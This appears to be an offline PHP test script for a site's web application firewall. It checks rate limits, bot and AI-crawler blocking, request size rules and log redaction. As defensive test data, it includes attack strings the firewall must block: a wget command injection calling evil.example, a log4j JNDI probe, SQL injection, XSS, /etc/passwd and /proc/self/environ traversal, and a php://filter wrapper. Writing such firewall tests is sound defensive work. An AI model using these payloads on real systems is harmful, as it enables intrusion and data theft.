<?php
declare(strict_types=1);

/**
 * Offline verifier for inc/waf.php. It exercises the pure evaluator and the
 * file-backed limiter without booting the live gate, so no request is blocked
 * and no production storage is touched.
 *
 * Run: php tools/verify-waf.php
 */

$root = dirname(__DIR__);
$tmp = sys_get_temp_dir() . '/atasoft-waf-' . bin2hex(random_bytes(6));
if (!is_dir($tmp) && !mkdir($tmp, 0700, true)) {
    fwrite(STDERR, "Could not create the temporary WAF store.\n");
    exit(1);
}
putenv('ATASOFT_WAF_STORAGE=' . $tmp);
putenv('ATASOFT_LOG_DIR=' . $tmp . '/logs');
putenv('ATASOFT_WAF_MODE=enforce');
putenv('ATASOFT_WAF_ALLOWLIST=');

require_once $root . '/inc/waf.php';

$passed = 0;
$failed = 0;

function waf_check(string $name, bool $ok, string $detail = ''): void
{
    global $passed, $failed;
    if ($ok) {
        $passed++;
        echo "  PASS  {$name}\n";
    } else {
        $failed++;
        echo "  FAIL  {$name}" . ($detail !== '' ? " :: {$detail}" : '') . "\n";
    }
}

/** @param array<string,mixed> $over */
function waf_req(array $over = []): array
{
    $headers = array_merge([
        'host' => 'atc24radar.atasoft.xyz',
        'user-agent' => 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/126 Safari/537.36',
        'accept' => 'text/html,application/xhtml+xml',
        'accept-language' => 'en-US,en;q=0.9',
        'sec-fetch-mode' => 'navigate',
    ], is_array($over['headers'] ?? null) ? $over['headers'] : []);
    unset($over['headers']);

    return array_merge([
        'method' => 'GET',
        'raw_uri' => '/',
        'path' => '/',
        'query' => '',
        'host' => 'atc24radar.atasoft.xyz',
        'protocol' => 'HTTP/1.1',
        'ip' => '198.51.100.20',
        'headers' => $headers,
        'content_length' => null,
        'content_type' => '',
        'get' => [],
        'post' => [],
    ], $over, ['headers' => $headers]);
}

function waf_inspect(array $over = []): array
{
    return atasoft_waf_inspect(waf_req($over));
}

function waf_blocked(array $over, string $reason = ''): bool
{
    $result = waf_inspect($over);
    if ($result['action'] !== 'block') {
        return false;
    }
    return $reason === '' || $result['reason'] === $reason;
}

echo "ATASOFT WAF verifier\n\n";

// --- clean traffic -------------------------------------------------------
waf_check('clean radar page is allowed', waf_inspect()['action'] === 'allow');
waf_check('clean data endpoint is allowed', waf_inspect(['path' => '/data.php', 'headers' => [
    'accept' => '*/*',
    'accept-language' => '',
    'user-agent' => 'curl/8.7.1',
]])['action'] === 'allow');
waf_check('clean ATIS query is allowed', waf_inspect(['path' => '/atis.php', 'query' => 'icao=IRFD'])['action'] === 'allow');
waf_check('privacy page is allowed', waf_inspect(['path' => '/privacy'])['action'] === 'allow');
waf_check('status page is allowed', waf_inspect(['path' => '/status/ATC24RDR-ABCD1234-ABCDEFG'])['action'] === 'allow');
waf_check('well-known verification file is allowed', waf_inspect(['path' => '/.well-known/atc24radar-verify.txt'])['action'] === 'allow');
waf_check('well-known traversal is blocked', waf_blocked(['path' => '/.well-known/../.env'], 'path_traversal'));
waf_check('nested dotfile under well-known is blocked', waf_inspect(['path' => '/.well-known/foo/.env'])['action'] === 'block');
$wellKnownTrace = waf_inspect(['method' => 'TRACE', 'path' => '/.well-known/atc24radar-verify.txt']);
waf_check('TRACE on well-known is blocked with 405', $wellKnownTrace['action'] === 'block' && $wellKnownTrace['status'] === 405);
waf_check('flight board remarks are not scanned as prose', waf_inspect([
    'method' => 'POST',
    'path' => '/flightboard.php',
    'content_length' => '200',
    'post' => ['callsign' => 'TEST1', 'rmk' => "' OR 1=1 -- <script>alert(1)</script>"],
])['action'] === 'allow');
waf_check('admin logo URL is allowed', waf_inspect([
    'method' => 'POST',
    'path' => '/admin.php',
    'content_length' => '200',
    'post' => ['action' => 'save', 'logo_url' => 'https://example.com/logo.png'],
])['action'] === 'allow');
waf_check('chat message prose is not blocked', waf_inspect([
    'method' => 'POST',
    'path' => '/api-chat.php',
    'content_length' => '200',
    'post' => ['message' => 'Can you select runway 27 for me?'],
])['action'] === 'allow');
waf_check('api health from curl is allowed', waf_inspect([
    'path' => '/api/health',
    'headers' => ['accept' => '*/*', 'accept-language' => '', 'user-agent' => 'curl/8.7.1'],
])['action'] === 'allow');
waf_check('OPTIONS preflight is allowed', waf_inspect(['method' => 'OPTIONS', 'path' => '/api/health'])['action'] === 'allow');
waf_check('empty user agent on a page is blocked', waf_blocked([
    'path' => '/',
    'headers' => ['user-agent' => '', 'accept' => 'text/html', 'accept-language' => 'en-US'],
], 'empty_user_agent'));
waf_check('empty user agent on the API is allowed', waf_inspect([
    'path' => '/api/health',
    'headers' => ['user-agent' => '', 'accept' => '*/*', 'accept-language' => ''],
])['action'] === 'allow');
waf_check('empty user agent on an ownership proof is allowed', waf_inspect([
    'path' => '/.well-known/atc24radar-verify.txt',
    'headers' => ['user-agent' => '', 'accept' => '*/*', 'accept-language' => ''],
])['action'] === 'allow');
waf_check('curl on a page is blocked', waf_blocked([
    'path' => '/download',
    'headers' => ['user-agent' => 'curl/8.7.1', 'accept' => 'text/html', 'accept-language' => ''],
], 'automation_client'));
waf_check('the installer download link accepts a machine client', waf_inspect([
    'path' => '/download/latest-version',
    'headers' => ['user-agent' => 'curl/8.7.1', 'accept' => 'application/octet-stream', 'accept-language' => ''],
])['action'] === 'allow');
waf_check('the installer download link accepts an empty user agent', waf_inspect([
    'path' => '/download/latest-version',
    'headers' => ['user-agent' => '', 'accept' => 'application/octet-stream', 'accept-language' => ''],
])['action'] === 'allow');
waf_check('semrush is blocked', waf_blocked([
    'path' => '/',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; SemrushBot/7~bl; +http://www.semrush.com/bot.html)'],
], 'unwanted_crawler'));

// --- sensitive paths and files ------------------------------------------
waf_check('wp-login is blocked', waf_blocked(['path' => '/wp-login.php'], 'sensitive_path'));
waf_check('phpmyadmin is blocked', waf_blocked(['path' => '/phpmyadmin/index.php'], 'sensitive_path'));
waf_check('dot path is blocked', waf_blocked(['path' => '/public/.git/config'], 'dot_path'));
waf_check('storage path is blocked', waf_blocked(['path' => '/storage/atc24radar.sqlite'], 'private_path'));
waf_check('backup SQL file is blocked', waf_blocked(['path' => '/backup.sql'], 'sensitive_file'));
waf_check('environment file is blocked', waf_blocked(['path' => '/.env'], 'dot_path'));
waf_check('a temporary config backup is blocked', waf_blocked(['path' => '/config.php~'], 'sensitive_file'));
waf_check('a direct etc/passwd request is blocked', waf_blocked(['path' => '/etc/passwd'], 'sensitive_path'));

// --- injection signatures -----------------------------------------------
waf_check('union select is blocked', waf_blocked(['path' => '/data', 'query' => 'q=1+UNION+SELECT+password+FROM+users'], 'sql_injection'));
waf_check('a SQL line comment is blocked', waf_blocked(['path' => '/data', 'query' => 'id=1--'], 'sql_comment'));
waf_check('boolean SQL injection is blocked', waf_blocked([
    'path' => '/data',
    'get' => ['q' => "1' OR '1'='1"],
], 'sql_injection_boolean'));
waf_check('script tag is blocked', waf_blocked(['path' => '/data', 'query' => 'q=%3Cscript%3Ealert(1)%3C/script%3E'], 'cross_site_scripting'));
waf_check('javascript URI is blocked', waf_blocked(['path' => '/data', 'query' => 'next=javascript:alert(1)'], 'cross_site_scripting'));
waf_check('path traversal is blocked', waf_blocked(['path' => '/data', 'query' => 'file=..%2F..%2Fetc%2Fpasswd'], 'path_traversal'));
waf_check('php filter wrapper is blocked', waf_blocked(['path' => '/data', 'query' => 'file=php://filter/convert.base64-encode/resource=index'], 'remote_code_execution'));
waf_check('log4j probe is blocked', waf_blocked(['path' => '/data', 'query' => 'x=${jndi:ldap://evil.example/a}'], 'log4j_probe'));
waf_check('command injection is blocked', waf_blocked(['path' => '/data', 'query' => 'host=x;wget+http://evil.example/a'], 'command_injection'));
waf_check('a backtick command is blocked', waf_blocked(['path' => '/data', 'query' => 'x=%60id%60'], 'command_injection'));
waf_check('null byte is blocked', waf_blocked(['path' => '/foo%00bar'], 'null_byte'));
waf_check('CRLF in the path is blocked', waf_blocked(['path' => '/foo%0d%0aBar'], 'crlf_injection'));

// --- methods, headers, size ---------------------------------------------
$trace = waf_inspect(['method' => 'TRACE']);
waf_check('TRACE is blocked with 405', $trace['action'] === 'block' && $trace['status'] === 405, json_encode($trace));
$put = waf_inspect(['method' => 'PUT', 'path' => '/data']);
waf_check('PUT is blocked with 405', $put['action'] === 'block' && $put['status'] === 405);
$optionsPage = waf_inspect(['method' => 'OPTIONS', 'path' => '/login']);
waf_check('OPTIONS outside the API is blocked with 405', $optionsPage['action'] === 'block' && $optionsPage['status'] === 405);
waf_check('GET on a POST-only endpoint is 405', waf_inspect(['path' => '/client-log.php'])['status'] === 405);
waf_check('HEAD on a POST-only endpoint is 405', waf_inspect(['method' => 'HEAD', 'path' => '/fpl-feed.php'])['status'] === 405);
waf_check('POST on the go-around API endpoint is allowed', waf_inspect(['method' => 'POST', 'path' => '/api/goarounds'])['action'] === 'allow');
waf_check('OPTIONS preflight on a POST-only API endpoint is allowed', waf_inspect(['method' => 'OPTIONS', 'path' => '/api/goarounds'])['action'] === 'allow');
waf_check('GET on the go-around endpoint is 405', waf_inspect(['path' => '/api/goarounds'])['status'] === 405);
waf_check('POST on the go-around endpoint is allowed', waf_inspect(['method' => 'POST', 'path' => '/api/goarounds'])['action'] === 'allow');
waf_check('chat keeps GET for reading messages', waf_inspect(['path' => '/api/chat'])['action'] === 'allow');
waf_check('scanner user agent is blocked', waf_blocked([
    'headers' => ['user-agent' => 'sqlmap/1.8.7#stable (https://sqlmap.org)'],
], 'attack_tool'));

// --- v7.0.5: AI crawlers out, Google and people in -------------------------
// The operator asked for exactly this split: search crawlers and ordinary
// visitors keep working; crawlers that exist to train a model or answer an AI
// prompt are refused. Every entry here is a positive check, so a future edit
// that broadens the rule to "contains bot" fails loudly instead of quietly
// de-indexing the site.
$searchAgents = [
    'Googlebot' => ['Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)', '66.249.66.1'],
    'Googlebot-Image' => ['Googlebot-Image/1.0', '66.249.66.1'],
    'Google-InspectionTool' => ['Mozilla/5.0 (compatible; Google-InspectionTool/1.0;)', '66.249.66.1'],
    'Bingbot' => ['Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)', '157.55.39.10'],
];
foreach ($searchAgents as $label => $row) {
    waf_check($label . ' from a published range is allowed', waf_inspect([
        'ip' => $row[1],
        'headers' => ['user-agent' => $row[0], 'accept-language' => 'en-US,en;q=0.9'],
    ])['action'] === 'allow');
}
waf_check('a non-search Google crawler is blocked', waf_blocked([
    'ip' => '66.249.66.1',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; GoogleOther)'],
], 'unwanted_crawler'));
waf_check('a fake Googlebot User-Agent is blocked', waf_blocked([
    'ip' => '198.51.100.20',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)'],
], 'unverified_search_bot'));
waf_check('a fake Bingbot User-Agent is blocked', waf_blocked([
    'ip' => '198.51.100.20',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)'],
], 'unverified_search_bot'));
putenv('ATASOFT_WAF_BOT_VERIFIED_IPS=203.0.113.7');
waf_check('an operator-verified test address passes as YandexBot', waf_inspect([
    'ip' => '203.0.113.7',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)'],
])['action'] === 'allow');
waf_check('a fake YandexBot User-Agent is blocked', waf_blocked([
    'ip' => '198.51.100.20',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; YandexBot/3.0; +http://yandex.com/bots)'],
], 'unverified_search_bot'));
putenv('ATASOFT_WAF_BOT_VERIFIED_IPS=');

$aiAgents = [
    'GPTBot' => 'Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; GPTBot/1.2; +https://openai.com/gptbot',
    'OAI-SearchBot' => 'Mozilla/5.0 (compatible; OAI-SearchBot/1.0; +https://openai.com/searchbot)',
    'ChatGPT-User' => 'Mozilla/5.0 (compatible; ChatGPT-User/1.0; +https://openai.com/bot)',
    'ClaudeBot' => 'Mozilla/5.0 (compatible; ClaudeBot/1.0; +claudebot@anthropic.com)',
    'CCBot' => 'CCBot/2.0 (https://commoncrawl.org/faq/)',
    'PerplexityBot' => 'Mozilla/5.0 (compatible; PerplexityBot/1.0; +https://perplexity.ai/perplexitybot)',
    'Bytespider' => 'Mozilla/5.0 (compatible; Bytespider; spider-feedback@bytedance.com)',
    'Amazonbot' => 'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_10_1) AppleWebKit/600.2.5 (KHTML, like Gecko) Version/8.0.2 Safari/600.2.5 (Amazonbot/0.1; +https://developer.amazon.com/support/amazonbot)',
    'meta-externalagent' => 'meta-externalagent/1.1 (+https://developers.facebook.com/docs/sharing/webmasters/crawler)',
    'Google-Extended' => 'Mozilla/5.0 (compatible; Google-Extended/1.0)',
];
foreach ($aiAgents as $label => $agent) {
    waf_check($label . ' is blocked as an AI crawler', waf_blocked([
        'headers' => ['user-agent' => $agent],
    ], 'ai_crawler'));
}
waf_check('an AI crawler is refused on the JSON API too', waf_blocked([
    'path' => '/data.php',
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; GPTBot/1.2)', 'accept' => '*/*', 'accept-language' => ''],
], 'ai_crawler'));
putenv('ATASOFT_WAF_AI_BLOCK=0');
waf_check('the AI rule can be switched off without disabling the gate', waf_inspect([
    'headers' => ['user-agent' => 'Mozilla/5.0 (compatible; GPTBot/1.2)'],
])['action'] === 'allow');
putenv('ATASOFT_WAF_AI_BLOCK=1');
putenv('ATASOFT_WAF_AI_BOTS=acme-ai');
waf_check('extra AI tokens are configurable', waf_blocked([
    'headers' => ['user-agent' => 'Mozilla/5.0 acme-ai/2.0'],
], 'ai_crawler'));
putenv('ATASOFT_WAF_AI_BOTS=');

// --- search crawlers vs the sign-in budget --------------------------------
// Every page is behind the login wall, so Googlebot follows each page's 302 to
// /login. The 30/min auth budget (and Cloudflare's 20/min edge rule) then
// answered a normal crawl with 403/429 and Search Console reported the site as
// blocked. The exemption must widen that one budget, not bypass the gate.
$googlebot = 'Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)';
$browser = 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 Chrome/141.0.0.0 Safari/537.36';
$googleIp = '66.249.66.1';
waf_check('Googlebot is recognised as a search crawler', atasoft_waf_is_search_bot($googlebot));
waf_check('an ordinary browser is not a search crawler', !atasoft_waf_is_search_bot($browser));
$crawlerLogin = atasoft_waf_limits_for(waf_req(['ip' => $googleIp, 'path' => '/login', 'headers' => ['user-agent' => $googlebot]]));
$browserLogin = atasoft_waf_limits_for(waf_req(['path' => '/login', 'headers' => ['user-agent' => $browser]]));
waf_check('a verified search crawler gets a crawl-sized sign-in budget', (int) ($crawlerLogin['auth']['limit'] ?? 0) >= 600);
waf_check('a browser keeps the tight sign-in budget', (int) ($browserLogin['auth']['limit'] ?? 0) === 30);
waf_check('the flood ceiling still applies to a search crawler', isset($crawlerLogin['global']));
$fakeCrawlerLimits = atasoft_waf_limits_for(waf_req(['path' => '/login', 'headers' => ['user-agent' => $googlebot]]));
waf_check('a fake crawler UA gets only the human sign-in budget', (int) ($fakeCrawlerLimits['auth']['limit'] ?? 0) === 30);
$pageLimits = atasoft_waf_limits_for(waf_req(['path' => '/', 'headers' => ['accept' => 'text/html']]));
waf_check('an HTML navigation has a 120/min page budget', (int) ($pageLimits['pages']['limit'] ?? 0) === 120);
waf_check('an API request has no page budget', !isset(atasoft_waf_limits_for(waf_req(['path' => '/data.php']))['pages']));
$botPageLimits = atasoft_waf_limits_for(waf_req(['ip' => $googleIp, 'path' => '/', 'headers' => ['accept' => 'text/html', 'user-agent' => $googlebot]]));
waf_check('a verified search crawler gets a high page budget', (int) ($botPageLimits['pages']['limit'] ?? 0) >= 3000);
$pageAllowed = true;
for ($i = 0; $i < 120; $i++) {
    $pageAllowed = $pageAllowed && atasoft_waf_counter($pageLimits['pages']['key'], 120, 60)['allowed'];
}
waf_check('120 HTML navigations fit the page budget', $pageAllowed);
waf_check('the 121st HTML navigation is refused', !atasoft_waf_counter($pageLimits['pages']['key'], 120, 60)['allowed']);
$safeUrl = atasoft_waf_safe_url(['path' => '/login', 'query' => 'code=secret-value&next=%2F']);
waf_check('log URL redacts the OAuth code', str_contains($safeUrl, 'code=[redacted]') && !str_contains($safeUrl, 'secret-value'), $safeUrl);

waf_check('header override is blocked', waf_blocked([
    'headers' => ['x-original-url' => '/admin.php'],
], 'header_override'));
waf_check('request smuggling pair is blocked', waf_blocked([
    'method' => 'POST',
    'path' => '/flightboard.php',
    'content_length' => '100',
    'headers' => ['transfer-encoding' => 'chunked'],
], 'request_smuggling'));
waf_check('invalid content length is blocked', waf_blocked([
    'method' => 'POST',
    'path' => '/flightboard.php',
    'content_length' => 'abc',
], 'invalid_content_length'));
waf_check('oversized page body is rejected with 413', waf_inspect([
    'method' => 'POST',
    'path' => '/flightboard.php',
    'content_length' => '3000000',
])['status'] === 413);
waf_check('oversized login body is rejected with 413', waf_inspect([
    'method' => 'POST',
    'path' => '/login',
    'content_length' => '70000',
])['status'] === 413);
waf_check('oversized fpl relay body is rejected with 413', waf_inspect([
    'method' => 'POST',
    'path' => '/fpl-feed.php',
    'content_length' => '600000',
])['status'] === 413);
waf_check('normal flight board body is allowed', waf_inspect([
    'method' => 'POST',
    'path' => '/flightboard.php',
    'content_length' => '100000',
])['action'] === 'allow');
waf_check('long query is rejected with 414', waf_inspect([
    'path' => '/data',
    'query' => str_repeat('a', 9000),
])['status'] === 414);
waf_check('too many parameters is blocked', waf_blocked([
    'path' => '/data',
    'get' => array_fill(0, 120, 'x'),
], 'too_many_parameters'));
waf_check('oversized cookie is blocked', waf_blocked([
    'headers' => ['cookie' => str_repeat('a', 9000)],
], 'cookie_too_long'));
waf_check('oversized header block is blocked', waf_blocked([
    'headers' => array_fill_keys(array_map(static fn (int $i): string => 'x-test-' . $i, range(1, 20)), str_repeat('a', 1000)),
], 'headers_too_large'));
waf_check('invalid Host is blocked', waf_blocked([
    'host' => 'evil host',
    'headers' => ['host' => 'evil host'],
], 'invalid_host'));

// --- v7.0.2: normal 1 Hz radar traffic is not abuse -----------------------
$_COOKIE['atasoft_session'] = 'unit-test-session-a';
$radarLimits = atasoft_waf_limits_for(waf_req(['path' => '/data.php']));
waf_check('data.php is budgeted per session, not per IP',
    isset($radarLimits['radar']) && str_starts_with((string) $radarLimits['radar']['key'], 'radar|s:'));
waf_check('radar budget leaves room for 1 Hz polling', (int) ($radarLimits['radar']['limit'] ?? 0) >= 600);
// Measured from src/: one radar tab is about 318 requests a minute (data.php,
// replay recorder, ATIS letter, chat x2, tracking, flight board, controllers,
// filed lists, status and the 60 s logo/image refreshes). Only one tab per
// browser records, so N tabs cost N*318 - (N-1)*60.
$radarTabPerMinute = 318;
$eightTabs = 8 * $radarTabPerMinute - 7 * 60;
$auxPages = 2 * 60; // follow-flight and sky-art-maker, both at 1 Hz
$measuredPeak = $eightTabs + $auxPages;
waf_check('radar budget fits eight tabs plus both auxiliary pages',
    (int) ($radarLimits['radar']['limit'] ?? 0) >= $measuredPeak,
    $measuredPeak . ' vs ' . (int) ($radarLimits['radar']['limit'] ?? 0));
waf_check('per-IP ceiling fits several tabs behind one address',
    (int) ($radarLimits['global']['limit'] ?? 0) >= 7200);
$peakAllowed = true;
for ($i = 0; $i < $measuredPeak; $i++) {
    $peakAllowed = $peakAllowed
        && atasoft_waf_counter('peak|' . $radarLimits['radar']['key'], (int) $radarLimits['radar']['limit'], 60)['allowed'];
}
waf_check('the measured eight-tab peak is never refused', $peakAllowed);
$recorderLimits = atasoft_waf_limits_for(waf_req([
    'method' => 'POST',
    'path' => '/api-replay.php',
    'content_length' => '20000',
]));
waf_check('the 1 Hz recorder is charged to the radar budget only',
    isset($recorderLimits['radar']) && !isset($recorderLimits['write']));
$formLimits = atasoft_waf_limits_for(waf_req(['method' => 'POST', 'path' => '/admin.php']));
waf_check('form posts use the write budget',
    isset($formLimits['write']) && !isset($formLimits['radar']) && isset($formLimits['auth']));
waf_check('write budget fits the busiest form traffic', (int) ($formLimits['write']['limit'] ?? 0) >= 1200);

$pollingAllowed = true;
for ($i = 0; $i < 120; $i++) {
    $pollingAllowed = $pollingAllowed
        && atasoft_waf_counter($radarLimits['radar']['key'], $radarLimits['radar']['limit'], 60)['allowed'];
}
waf_check('two minutes of 1 Hz polling fits the radar budget', $pollingAllowed);
$recordingAllowed = true;
for ($i = 0; $i < 120; $i++) {
    $recordingAllowed = $recordingAllowed
        && atasoft_waf_counter($recorderLimits['radar']['key'], $recorderLimits['radar']['limit'], 60)['allowed'];
}
waf_check('two minutes of replay recording fits the radar budget', $recordingAllowed);

$_COOKIE['atasoft_session'] = 'unit-test-session-b';
$otherLimits = atasoft_waf_limits_for(waf_req(['path' => '/data.php']));
waf_check('a second session gets its own radar budget',
    (string) $otherLimits['radar']['key'] !== (string) $radarLimits['radar']['key']);
unset($_COOKIE['atasoft_session']);
$anonLimits = atasoft_waf_limits_for(waf_req(['path' => '/data.php']));
waf_check('signed-out traffic falls back to the address budget',
    str_starts_with((string) $anonLimits['radar']['key'], 'radar|i:'));

for ($i = 0; $i < 19; $i++) {
    atasoft_waf_note_violation('198.51.100.77');
}
waf_check('nineteen refusals do not ban an address', atasoft_waf_ban_remaining('198.51.100.77') === 0);
atasoft_waf_note_violation('198.51.100.77');
waf_check('twenty refusals ban an address', atasoft_waf_ban_remaining('198.51.100.77') > 0);
@unlink(atasoft_waf_ban_file('198.51.100.77'));

// --- v7.0.2.2: IPv6 is counted per /64 ------------------------------------
waf_check('IPv6 is grouped by /64',
    atasoft_waf_ip_bucket('2001:db8:1:2:aaaa::1') === '2001:db8:1:2::/64');
waf_check('two hosts in one /64 share a bucket',
    atasoft_waf_ip_bucket('2001:db8:1:2:aaaa::1') === atasoft_waf_ip_bucket('2001:db8:1:2:bbbb::9'));
waf_check('a different /64 is a different bucket',
    atasoft_waf_ip_bucket('2001:db8:1:3::1') !== atasoft_waf_ip_bucket('2001:db8:1:2::1'));
waf_check('IPv4 stays a single host', atasoft_waf_ip_bucket('198.51.100.20') === '198.51.100.20');
waf_check('IPv4-mapped IPv6 is treated as IPv4',
    atasoft_waf_ip_bucket('::ffff:198.51.100.20') === '198.51.100.20');
waf_check('a /64 ban covers every host in it',
    atasoft_waf_ban_file('2001:db8:1:2:aaaa::1') === atasoft_waf_ban_file('2001:db8:1:2:bbbb::9'));

$_COOKIE['atasoft_session'] = 'v6-test';
$v6a = atasoft_waf_limits_for(waf_req(['ip' => '2001:db8:1:2:aaaa::1', 'path' => '/data.php']));
$v6b = atasoft_waf_limits_for(waf_req(['ip' => '2001:db8:1:2:bbbb::9', 'path' => '/data.php']));
waf_check('IPv6 hosts in one /64 share the IP ceiling',
    (string) $v6a['global']['key'] === (string) $v6b['global']['key']);
unset($_COOKIE['atasoft_session']);
$anonV6a = atasoft_waf_limits_for(waf_req(['ip' => '2001:db8:1:2:aaaa::1', 'path' => '/data.php']));
$anonV6b = atasoft_waf_limits_for(waf_req(['ip' => '2001:db8:1:2:bbbb::9', 'path' => '/data.php']));
waf_check('signed-out IPv6 hosts in one /64 share the radar budget',
    (string) $anonV6a['radar']['key'] === (string) $anonV6b['radar']['key']);

// --- helpers --------------------------------------------------------------
waf_check('plain browser visitors are still allowed', waf_inspect()['action'] === 'allow');
waf_check('loopback is allowlisted', atasoft_waf_is_allowlisted('127.0.0.1'));
putenv('ATASOFT_WAF_ALLOWLIST=10.0.0.0/8');
waf_check('configured CIDR allowlist works', atasoft_waf_is_allowlisted('10.1.2.3'));
putenv('ATASOFT_WAF_ALLOWLIST=');
waf_check('public IP is not allowlisted', !atasoft_waf_is_allowlisted('8.8.8.8'));
waf_check('api health is JSON', atasoft_waf_is_json_path('/api/health'));
waf_check('api docs is HTML', !atasoft_waf_is_json_path('/api/docs'));
waf_check('login is an auth path', atasoft_waf_is_auth_path('/login'));
waf_check('data is an API path', atasoft_waf_is_api_path('/data.php'));
waf_check('well-known helper works', atasoft_waf_is_well_known('/.well-known/acme-challenge/x'));

// --- limiter and ban ------------------------------------------------------
$first = atasoft_waf_counter('unit|1.2.3.4', 2, 60);
$second = atasoft_waf_counter('unit|1.2.3.4', 2, 60);
$third = atasoft_waf_counter('unit|1.2.3.4', 2, 60);
waf_check('limiter allows the first request', $first['allowed']);
waf_check('limiter allows the second request', $second['allowed']);
waf_check('limiter refuses the third request', !$third['allowed']);
waf_check('limiter returns a retry window', $third['retry_after'] > 0);
waf_check('limiter is per key', atasoft_waf_counter('unit|5.6.7.8', 2, 60)['allowed']);

atasoft_waf_ban_add('198.51.100.9', 60);
waf_check('temporary ban is stored', atasoft_waf_ban_remaining('198.51.100.9') > 0);
@unlink(atasoft_waf_ban_file('198.51.100.9'));
waf_check('expired ban is cleared', atasoft_waf_ban_remaining('198.51.100.9') === 0);

// --- hardened WAF rules ---------------------------------------------------
waf_check('Transfer-Encoding without Content-Length is smuggling',
    waf_blocked(['method' => 'POST', 'path' => '/api-chat.php', 'headers' => ['transfer-encoding' => 'chunked']], 'request_smuggling'));
waf_check('Content-Length plus Transfer-Encoding is smuggling',
    waf_blocked(['method' => 'POST', 'path' => '/api-chat.php', 'content_length' => '12', 'headers' => ['transfer-encoding' => 'chunked']], 'request_smuggling'));
waf_check('duplicate comma Content-Length is refused',
    waf_blocked(['method' => 'POST', 'path' => '/api-chat.php', 'content_length' => '12, 12', 'headers' => ['content-length' => '12, 12']], 'invalid_content_length'));
waf_check('non-canonical leading-zero Content-Length is refused',
    waf_blocked(['method' => 'POST', 'path' => '/api-chat.php', 'content_length' => '012', 'headers' => ['content-length' => '012']], 'invalid_content_length'));
waf_check('CRLF in a header value is refused',
    waf_blocked(['headers' => ['x-test' => "a\r\nInjected: 1"]], 'crlf_injection'));
waf_check('spoofed Mozilla + curl UA is refused',
    waf_blocked(['path' => '/api/health', 'headers' => ['user-agent' => 'Mozilla/5.0 curl/8.7.1']], 'user_agent_spoof'));
waf_check('control character in UA is refused',
    waf_blocked(['headers' => ['user-agent' => "Mozilla/5.0\x01bad"]], 'malformed_user_agent'));
waf_check('stacked SQL statement is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=;drop table users'], 'sql_injection'));
waf_check('extractvalue SQL probe is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=extractvalue(1,concat(1,version()))'], 'sql_injection'));
waf_check('img onerror XSS is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=<img src=x onerror=alert(1)>'], 'cross_site_scripting'));
waf_check('srcdoc XSS is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=<iframe srcdoc=alert(1)>'], 'cross_site_scripting'));
waf_check('command substitution with whoami is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=;whoami'], 'command_injection'));
waf_check('proc self environ traversal is blocked',
    waf_blocked(['path' => '/data.php', 'query' => 'x=/proc/self/environ'], 'path_traversal'));
waf_check('the /logs directory is a private path',
    waf_blocked(['path' => '/logs/76.32.6.167-2026-12-17-17-40-api_auth_failed.log'], 'private_path'));

// --- /logs event files ----------------------------------------------------
$logsDir = $tmp . '/logs';
atasoft_security_log('api_auth_failed', [
    'reason' => 'login_required',
    'password' => 'hunter2',
    'token' => 'super-secret-token',
    'api_key' => 'k-123',
    'note' => 'Bearer abc.def.ghi password=hunter2',
], '76.32.6.167');
$files = glob($logsDir . '/76.32.6.167-*-api_auth_failed.log') ?: [];
waf_check('security log writes a file into /logs', count($files) === 1);
$logFile = $files[0] ?? '';
waf_check('log file name is IP-DATE-TIME-EVENT.log',
    $logFile !== '' && preg_match('#/76\.32\.6\.167-\d{4}-\d{2}-\d{2}-\d{2}-\d{2}-api_auth_failed\.log$#', $logFile) === 1, $logFile);
$line = $logFile !== '' ? trim((string) @file_get_contents($logFile)) : '';
waf_check('log line starts with full ISO timestamp with seconds',
    preg_match('/^\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}[+-]\d{2}:\d{2} ip=76\.32\.6\.167 event=api_auth_failed details=\{/', $line) === 1, $line);
waf_check('log line masks password, token, API key and bearer value',
    $line !== '' && !str_contains($line, 'hunter2') && !str_contains($line, 'super-secret-token') && !str_contains($line, 'k-123') && !str_contains($line, 'abc.def.ghi')
    && str_contains($line, '[redacted]'));
waf_check('log detail JSON is valid and single line',
    $line !== '' && substr_count($line, "\n") === 0 && is_array(json_decode(substr($line, (int) strpos($line, 'details=') + 8), true)));

atasoft_waf_log(['action' => 'block', 'reason' => 'sql_injection', 'status' => 403, 'score' => 0,
    'ip' => '76.32.6.167', 'ip_hash' => atasoft_waf_ip_hash('76.32.6.167'), 'method' => 'GET',
    'path' => '/data.php', 'url' => '/data.php?x=union+select']);
$wafLogs = glob($logsDir . '/76.32.6.167-*-waf_block.log') ?: [];
waf_check('WAF block is mirrored to /logs as waf_block', count($wafLogs) === 1);

atasoft_security_log('rate_limit', ['password' => 'p'], '76.32.6.167');
atasoft_security_log('rate_limit', ['scope' => 'auth_store'], '76.32.6.167');
$rateLogs = glob($logsDir . '/76.32.6.167-*-rate_limit.log') ?: [];
waf_check('files group by IP, minute and event', count($rateLogs) === 1);
waf_check('two lines append to the same minute/event file',
    count($rateLogs) === 1 && substr_count((string) @file_get_contents($rateLogs[0]), "\n") === 2);
waf_check('/logs/.htaccess denies web access',
    str_contains((string) @file_get_contents($root . '/logs/.htaccess'), 'Require all denied')
    && str_contains((string) @file_get_contents($root . '/logs/.htaccess'), 'Deny from all'));

// --- cleanup -------------------------------------------------------------
